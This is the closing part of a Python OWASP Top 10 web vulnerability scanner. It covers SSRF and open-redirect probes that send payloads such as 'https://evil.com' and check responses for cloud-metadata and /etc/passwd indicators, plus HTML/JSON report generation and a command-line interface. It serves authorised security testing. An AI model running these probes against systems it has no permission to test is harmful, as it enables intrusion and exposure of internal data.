            qs = urllib.parse.parse_qs(parsed.query)
            for p in qs:
                if p.lower() in self.SSRF_PARAM_NAMES:
                    endpoints.append((full, p, "GET"))

        for form in soup.find_all("form"):
            action = urllib.parse.urljoin(self.target, form.get("action", ""))
            method = form.get("method", "GET").upper()
            for inp in form.find_all("input"):
                name = inp.get("name", "").lower()
                if name in self.SSRF_PARAM_NAMES:
                    endpoints.append((action, name, method))

        # Also try direct params
        for param in self.SSRF_PARAM_NAMES[:10]:
            endpoints.append((self.target, param, "GET"))

        return endpoints

    def _check_url_params(self):
        Printer.info("Testing SSRF in URL parameters …")
        endpoints = self._find_url_params()
        for (url, param, method) in endpoints[:20]:
            for payload in SSRF_PAYLOADS[:8]:
                params = {param: payload}
                resp = (
                    self.http.get(url, params=params)
                    if method == "GET" else
                    self.http.post(url, data=params)
                )
                if resp is None:
                    continue
                # Check for SSRF indicators
                indicators = [
                    "ami-", "instance-id", "local-ipv4",  # AWS metadata
                    "root:", "/bin/", "uid=",              # LFI via file://
                    "127.0.0.1", "localhost",
                ]
                for indicator in indicators:
                    if indicator in resp.text:
                        self.add(
                            owasp_code="A10", category="SSRF",
                            severity="CRITICAL", cwe="CWE-918",
                            title=f"Server-Side Request Forgery (SSRF) — Parameter '{param}'",
                            description="Server fetched internal resource based on user-supplied URL.",
                            url=url, parameter=param, payload=payload,
                            evidence=resp.text[:300],
                            remediation="Validate/allowlist URLs. Block internal address ranges.",
                        )
                        return

    def _check_open_redirect(self):
        Printer.info("Testing open redirect …")
        redirect_params = ["redirect", "return", "next", "dest", "goto", "url", "continue", "returnUrl"]
        redirect_payloads = ["https://evil.com", "//evil.com", "/\\evil.com"]
        for param in redirect_params:
            for payload in redirect_payloads:
                resp = self.http.session.get(
                    self.target,
                    params={param: payload},
                    timeout=5,
                    allow_redirects=False
                )
                if resp and resp.status_code in [301, 302, 303, 307, 308]:
                    location = resp.headers.get("Location", "")
                    if "evil.com" in location:
                        self.add(
                            owasp_code="A10", category="SSRF",
                            severity="MEDIUM", cwe="CWE-601",
                            title=f"Open Redirect — Parameter '{param}'",
                            description="Application redirects to arbitrary external URL.",
                            url=self.target, parameter=param, payload=payload,
                            evidence=f"Location: {location}",
                            remediation="Validate redirect URLs against allowlist.",
                        )
                        return

    def _check_webhook_endpoints(self):
        Printer.info("Checking webhook / fetch endpoints for SSRF …")
        webhook_paths = ["/webhook", "/api/webhook", "/fetch", "/api/fetch",
                         "/preview", "/screenshot", "/render", "/api/proxy"]
        for path in webhook_paths:
            url = self.url(path)
            for payload in SSRF_PAYLOADS[:4]:
                resp = self.http.post(url, json_data={"url": payload})
                if resp and resp.status_code in [200, 201]:
                    if any(ind in resp.text for ind in ["127.0.0.1", "localhost", "ami-", "root:"]):
                        self.add(
                            owasp_code="A10", category="SSRF",
                            severity="CRITICAL", cwe="CWE-918",
                            title=f"SSRF via Webhook Endpoint: {path}",
                            description="Webhook endpoint fetches arbitrary internal URLs.",
                            url=url, payload=payload,
                            evidence=resp.text[:200],
                            remediation="Validate/allowlist URLs. Block internal IP ranges.",
                        )
                        break


# ══════════════════════════════════════════════════════════════════════════════
#  HTML REPORT GENERATOR
# ══════════════════════════════════════════════════════════════════════════════

class ReportGenerator:

    @staticmethod
    def generate_html(target: str, findings: List[Finding], elapsed: float, outfile: str):
        sev_counts = defaultdict(int)
        for f in findings:
            sev_counts[f.severity] += 1

        total = len(findings)
        risk_level = (
            "CRITICAL" if sev_counts["CRITICAL"] else
            "HIGH"     if sev_counts["HIGH"]     else
            "MEDIUM"   if sev_counts["MEDIUM"]   else
            "LOW"      if sev_counts["LOW"]       else
            "INFO"
        )
        risk_colors = {
            "CRITICAL": "#dc2626", "HIGH": "#9333ea",
            "MEDIUM": "#f59e0b",   "LOW": "#06b6d4", "INFO": "#6b7280"
        }

        rows = ""
        for f in sorted(findings, key=lambda x: -SEVERITY_ORDER.get(x.severity, 0)):
            color = risk_colors.get(f.severity, "#6b7280")
            payload_html = html.escape(f.payload) if f.payload else "—"
            evidence_html = html.escape(f.evidence[:300]) if f.evidence else "—"
            rows += f"""
            <tr>
              <td><span class="sev-badge" style="background:{color}">{f.severity}</span></td>
              <td><code style="color:#0ea5e9">{f.owasp_code}</code></td>
              <td><strong>{html.escape(f.title)}</strong><br>
                <small style="color:#94a3b8">{html.escape(f.description)}</small></td>
              <td><code style="font-size:11px;color:#f97316">{html.escape(f.url)}</code></td>
              <td><code style="color:#22c55e;font-size:11px;word-break:break-all">{payload_html}</code></td>
              <td style="font-size:11px;color:#e2e8f0">{evidence_html}</td>
              <td style="font-size:11px;color:#94a3b8">{html.escape(f.remediation)}</td>
            </tr>"""

        owasp_sections = ""
        owasp_names = {
            "A01": "Broken Access Control",       "A02": "Cryptographic Failures",
            "A03": "Injection",                    "A04": "Insecure Design",
            "A05": "Security Misconfiguration",    "A06": "Vulnerable & Outdated Components",
            "A07": "Auth Failures",               "A08": "Software & Data Integrity Failures",
            "A09": "Security Logging Failures",    "A10": "SSRF",
        }
        for code, name in owasp_names.items():
            code_findings = [f for f in findings if f.owasp_code == code]
            badge_color = risk_colors.get(
                max(code_findings, key=lambda x: SEVERITY_ORDER.get(x.severity, 0)).severity
                if code_findings else "INFO"
            ) if code_findings else "#1e293b"
            count = len(code_findings)
            owasp_sections += f"""
            <div class="owasp-card" style="border-left:4px solid {badge_color}">
              <div style="display:flex;justify-content:space-between;align-items:center">
                <strong style="color:#e2e8f0">[{code}] {name}</strong>
                <span class="sev-badge" style="background:{badge_color}">{count} finding{'s' if count != 1 else ''}</span>
              </div>
              <a href="{OWASP_REFS.get(code,'#')}" style="color:#38bdf8;font-size:12px" target="_blank">OWASP Reference →</a>
            </div>"""

        html_content = f"""<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width,initial-scale=1">
  <title>OWASP Scan Report — {html.escape(target)}</title>
  <style>
    *{{box-sizing:border-box;margin:0;padding:0}}
    body{{font-family:'Segoe UI',Arial,sans-serif;background:#0f172a;color:#e2e8f0;line-height:1.6}}
    .container{{max-width:1400px;margin:0 auto;padding:24px}}
    header{{background:linear-gradient(135deg,#1e3a5f,#0f172a);padding:32px;border-radius:12px;margin-bottom:24px;border:1px solid #1e40af}}
    h1{{font-size:28px;color:#38bdf8;margin-bottom:8px}}
    .meta{{color:#94a3b8;font-size:14px}}
    .stats-grid{{display:grid;grid-template-columns:repeat(auto-fit,minmax(150px,1fr));gap:16px;margin-bottom:24px}}
    .stat-card{{background:#1e293b;border-radius:8px;padding:20px;text-align:center;border:1px solid #334155}}
    .stat-number{{font-size:36px;font-weight:bold;display:block}}
    .stat-label{{font-size:13px;color:#94a3b8}}
    .risk-badge{{display:inline-block;padding:4px 16px;border-radius:4px;font-size:12px;font-weight:bold;color:#fff}}
    .sev-badge{{display:inline-block;padding:3px 10px;border-radius:4px;font-size:11px;font-weight:bold;color:#fff}}
    section{{background:#1e293b;border-radius:8px;padding:24px;margin-bottom:24px;border:1px solid #334155}}
    h2{{color:#38bdf8;font-size:18px;margin-bottom:16px;padding-bottom:8px;border-bottom:1px solid #334155}}
    table{{width:100%;border-collapse:collapse;font-size:13px}}
    th{{background:#0f172a;color:#94a3b8;padding:10px 12px;text-align:left;font-weight:600;text-transform:uppercase;font-size:11px}}
    td{{padding:12px;border-bottom:1px solid #1e293b;vertical-align:top}}
    tr:hover td{{background:#0f172a}}
    .owasp-card{{background:#0f172a;border-radius:8px;padding:16px;margin-bottom:12px}}
    code{{background:#0f172a;padding:2px 6px;border-radius:4px;font-family:monospace}}
    footer{{text-align:center;color:#475569;font-size:12px;margin-top:24px}}
    .progress-bar-bg{{background:#0f172a;border-radius:4px;height:8px;margin-top:4px}}
    .progress-bar{{height:8px;border-radius:4px}}
  </style>
</head>
<body>
<div class="container">
  <header>
    <h1>🔍 OWASP Top 10 Vulnerability Report</h1>
    <div class="meta">
      <strong>Target:</strong> {html.escape(target)} &nbsp;|&nbsp;
      <strong>Scan Date:</strong> {datetime.now().strftime('%Y-%m-%d %H:%M:%S')} &nbsp;|&nbsp;
      <strong>Duration:</strong> {elapsed:.1f}s &nbsp;|&nbsp;
      <strong>Tool:</strong> OWASP Scan v{VERSION} by Kandeel &nbsp;|&nbsp;
      <strong>Risk Level:</strong>
      <span class="risk-badge" style="background:{risk_colors.get(risk_level,'#6b7280')}">{risk_level}</span>
    </div>
  </header>

  <div class="stats-grid">
    <div class="stat-card">
      <span class="stat-number" style="color:#e2e8f0">{total}</span>
      <span class="stat-label">Total Findings</span>
    </div>
    <div class="stat-card">
      <span class="stat-number" style="color:#dc2626">{sev_counts['CRITICAL']}</span>
      <span class="stat-label">Critical</span>
    </div>
    <div class="stat-card">
      <span class="stat-number" style="color:#9333ea">{sev_counts['HIGH']}</span>
      <span class="stat-label">High</span>
    </div>
    <div class="stat-card">
      <span class="stat-number" style="color:#f59e0b">{sev_counts['MEDIUM']}</span>
      <span class="stat-label">Medium</span>
    </div>
    <div class="stat-card">
      <span class="stat-number" style="color:#06b6d4">{sev_counts['LOW']}</span>
      <span class="stat-label">Low</span>
    </div>
    <div class="stat-card">
      <span class="stat-number" style="color:#6b7280">{sev_counts['INFO']}</span>
      <span class="stat-label">Info</span>
    </div>
  </div>

  <section>
    <h2>📊 OWASP Top 10 Coverage</h2>
    <div>{owasp_sections}</div>
  </section>

  <section>
    <h2>🎯 Findings</h2>
    <div style="overflow-x:auto">
    <table>
      <thead>
        <tr>
          <th>Severity</th><th>OWASP</th><th>Title & Description</th>
          <th>URL</th><th>Payload</th><th>Evidence</th><th>Remediation</th>
        </tr>
      </thead>
      <tbody>{rows if rows else '<tr><td colspan="7" style="text-align:center;color:#22c55e;padding:24px">✅ No vulnerabilities detected</td></tr>'}</tbody>
    </table>
    </div>
  </section>

  <footer>
    Generated by OWASP Scan v{VERSION} by Kandeel &nbsp;•&nbsp; {datetime.now().strftime('%Y-%m-%d')} &nbsp;•&nbsp;
    Only use against systems you own or have permission to test.
  </footer>
</div>
</body>
</html>"""

        with open(outfile, "w", encoding="utf-8") as fh:
            fh.write(html_content)
        Printer.ok(f"HTML report → {outfile}")

    @staticmethod
    def generate_json(target: str, findings: List[Finding], elapsed: float, outfile: str):
        data = {
            "tool":     f"OWASP Scan v{VERSION}",
            "author":   "Kandeel",
            "target":   target,
            "date":     datetime.now().isoformat(),
            "duration": round(elapsed, 2),
            "summary": {
                "total":    len(findings),
                "critical": sum(1 for f in findings if f.severity == "CRITICAL"),
                "high":     sum(1 for f in findings if f.severity == "HIGH"),
                "medium":   sum(1 for f in findings if f.severity == "MEDIUM"),
                "low":      sum(1 for f in findings if f.severity == "LOW"),
                "info":     sum(1 for f in findings if f.severity == "INFO"),
            },
            "findings": [f.to_dict() for f in findings],
        }
        with open(outfile, "w", encoding="utf-8") as fh:
            json.dump(data, fh, indent=2)
        Printer.ok(f"JSON report → {outfile}")

    @staticmethod
    def print_summary(findings: List[Finding], elapsed: float):
        sev_counts = defaultdict(int)
        for f in findings:
            sev_counts[f.severity] += 1

        print(f"\n{Fore.WHITE + Style.BRIGHT}{'═'*70}")
        print(f"  SCAN COMPLETE  —  {elapsed:.1f}s")
        print(f"{'═'*70}{Style.RESET_ALL}")
        print(f"\n  {Fore.WHITE}Total Findings  : {Style.BRIGHT}{len(findings)}{Style.RESET_ALL}")
        print(f"  {SEVERITY_COLORS['CRITICAL']}Critical        : {sev_counts['CRITICAL']}{Style.RESET_ALL}")
        print(f"  {SEVERITY_COLORS['HIGH']}High            : {sev_counts['HIGH']}{Style.RESET_ALL}")
        print(f"  {SEVERITY_COLORS['MEDIUM']}Medium          : {sev_counts['MEDIUM']}{Style.RESET_ALL}")
        print(f"  {SEVERITY_COLORS['LOW']}Low             : {sev_counts['LOW']}{Style.RESET_ALL}")
        print(f"  {SEVERITY_COLORS['INFO']}Info            : {sev_counts['INFO']}{Style.RESET_ALL}")

        if sev_counts["CRITICAL"]:
            print(f"\n  {Fore.RED + Style.BRIGHT}⚠  CRITICAL vulnerabilities found — act immediately!{Style.RESET_ALL}")
        elif sev_counts["HIGH"]:
            print(f"\n  {Fore.MAGENTA + Style.BRIGHT}⚠  HIGH severity findings require prompt attention.{Style.RESET_ALL}")
        elif len(findings) == 0:
            print(f"\n  {Fore.GREEN + Style.BRIGHT}✓  No vulnerabilities detected.{Style.RESET_ALL}")

        print(f"\n{'─'*70}\n")


# ══════════════════════════════════════════════════════════════════════════════
#  MAIN SCANNER ENGINE
# ══════════════════════════════════════════════════════════════════════════════

class Scanner:

    def __init__(self, args):
        self.target   = args.url.rstrip("/")
        self.threads  = args.threads
        self.timeout  = args.timeout
        self.findings = []

        cookies = {}
        if args.cookie:
            for pair in args.cookie.split(";"):
                pair = pair.strip()
                if "=" in pair:
                    k, v = pair.split("=", 1)
                    cookies[k.strip()] = v.strip()

        self.http = HttpClient(
            cookies=cookies,
            timeout=self.timeout,
            proxy=args.proxy if hasattr(args, "proxy") else None
        )

        ts = datetime.now().strftime("%Y%m%d_%H%M%S")
        domain = urllib.parse.urlparse(self.target).netloc.replace(":", "_")
        self.html_out = args.output if args.output else f"report_{domain}_{ts}.html"
        self.json_out = self.html_out.replace(".html", ".json")

    def run(self):
        Printer.banner(self.target, self.threads)

        # Verify target is reachable
        Printer.info("Verifying target …")
        resp = self.http.get(self.target)
        if resp is None:
            Printer.error(f"Cannot reach {self.target}. Check URL and connectivity.")
            sys.exit(1)
        Printer.ok(f"Target reachable — HTTP {resp.status_code} — Server: {resp.headers.get('Server','unknown')}")

        start = time.time()

        modules = [
            A01_BrokenAccessControl,
            A02_CryptographicFailures,
            A03_Injection,
            A04_InsecureDesign,
            A05_SecurityMisconfiguration,
            A06_VulnerableComponents,
            A07_AuthFailures,
            A08_IntegrityFailures,
            A09_LoggingFailures,
            A10_SSRF,
        ]

        for ModuleClass in modules:
            try:
                mod = ModuleClass(self.http, self.target, self.findings)
                mod.run()
            except KeyboardInterrupt:
                Printer.warn("Interrupted — generating partial report …")
                break
            except Exception as e:
                Printer.error(f"Module {ModuleClass.__name__} error: {e}")

        elapsed = time.time() - start

        ReportGenerator.print_summary(self.findings, elapsed)
        ReportGenerator.generate_html(self.target, self.findings, elapsed, self.html_out)
        ReportGenerator.generate_json(self.target, self.findings, elapsed, self.json_out)


# ══════════════════════════════════════════════════════════════════════════════
#  CLI ENTRY POINT
# ══════════════════════════════════════════════════════════════════════════════

def parse_args():
    parser = argparse.ArgumentParser(
        prog="owasp-scan",
        description="OWASP Top 10 Web Vulnerability Scanner v" + VERSION,
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python3 scanner.py -u https://target.com
  python3 scanner.py -u http://192.168.1.100 -c "session=abc123; PHPSESSID=xyz"
  python3 scanner.py -u https://ctf.site.com -t 20 --timeout 8 -o ctf_report.html
  python3 scanner.py -u https://target.com --proxy http://127.0.0.1:8080

Legal:
  Only scan systems you own or have explicit written permission to test.
        """
    )
    parser.add_argument("-u",  "--url",     required=True,  help="Target URL (e.g. https://target.com)")
    parser.add_argument("-c",  "--cookie",  default=None,   help="Session cookies (e.g. 'session=abc; token=xyz')")
    parser.add_argument("-t",  "--threads", type=int, default=10, help="Number of threads (default: 10)")
    parser.add_argument("-T",  "--timeout", type=int, default=10, help="Request timeout in seconds (default: 10)")
    parser.add_argument("-o",  "--output",  default=None,   help="Output HTML report filename")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    return parser.parse_args()


def main():
    args = parse_args()
    if not args.url.startswith(("http://", "https://")):
        print(f"{Fore.RED}[!] URL must start with http:// or https://{Style.RESET_ALL}")
        sys.exit(1)
    scanner = Scanner(args)
    scanner.run()


if __name__ == "__main__":
    main()
